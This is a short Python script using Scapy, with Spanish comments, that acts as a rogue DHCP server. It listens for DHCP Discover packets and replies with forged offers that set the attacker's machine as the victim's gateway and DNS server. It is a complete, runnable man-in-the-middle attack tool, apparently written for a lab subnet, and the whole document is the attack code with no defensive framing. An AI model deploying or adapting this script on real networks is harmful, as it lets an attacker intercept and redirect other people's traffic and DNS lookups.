from scapy.all import *

ATTACKER_IP = "192.168.140.132"
ATTACKER_MAC = get_if_hwaddr("eth0")

def dhcp_spoof(pkt):
    if DHCP in pkt and pkt[DHCP].options[0][1] == 1:  # DHCP Discover
        print(f"[*] DHCP Discover de {pkt[Ether].src}")

        # Construir DHCP Offer falso — ofrecemos IP de víctima pero le decimos
        # que el gateway y DNS son el atacante
        offer = (
            Ether(src=ATTACKER_MAC, dst=pkt[Ether].src) /
            IP(src=ATTACKER_IP, dst="255.255.255.255") /
            UDP(sport=67, dport=68) /
            BOOTP(
                op=2,
                yiaddr="192.168.140.120",    # IP ofrecida a la víctima
                siaddr=ATTACKER_IP,          # Servidor DHCP falso
                chaddr=pkt[Ether].src
            ) /
            DHCP(options=[
                ("message-type", "offer"),
                ("subnet_mask", "255.255.255.0"),
                ("router", ATTACKER_IP),          # Gateway = atacante
                ("name_server", ATTACKER_IP),     # DNS = atacante
                ("lease_time", 3600),
                "end"
            ])
        )
        sendp(offer, iface="eth0", verbose=False)
        print(f"[+] DHCP Offer enviado → gateway/DNS apuntan a {ATTACKER_IP}")

print("[*] Esperando DHCP Discover en 192.168.140.0/24...")
sniff(filter="udp and (port 67 or port 68)", prn=dhcp_spoof, iface="eth0")
